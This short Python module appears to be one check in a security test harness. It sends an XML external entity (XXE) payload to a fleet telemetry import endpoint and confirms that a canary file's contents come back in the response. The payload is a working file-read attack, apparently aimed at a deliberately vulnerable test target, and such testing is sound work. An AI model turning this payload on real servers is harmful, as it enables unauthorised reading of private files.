"""V-04 XXE (CWE-611) — POST /api/v1/telemetry/import resolves external XML entities."""

from __future__ import annotations

from common import http

VULN_ID = "V-04"
TITLE = "XXE"

PAYLOAD = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE telemetry [<!ENTITY xxe SYSTEM "file://{canary}">]>
<telemetry><plate>&xxe;</plate><speed>42</speed><odometer>1000</odometer></telemetry>
"""


def exploit(ctx):
    body = PAYLOAD.format(canary=ctx.canary_file)
    resp = http(
        "POST",
        ctx.url("/api/v1/telemetry/import"),
        headers={**ctx.auth("driver"), "Content-Type": "application/xml"},
        body=body,
    )
    if resp.status == 200:
        data = resp.json() or {}
        plate = str(data.get("plate", ""))
        if "FLEETSEC-CANARY" in plate:
            return True, f"external entity expanded: plate={plate.strip()!r} from {ctx.canary_file}"
    return False, f"HTTP {resp.status}: {resp.body[:140]}"
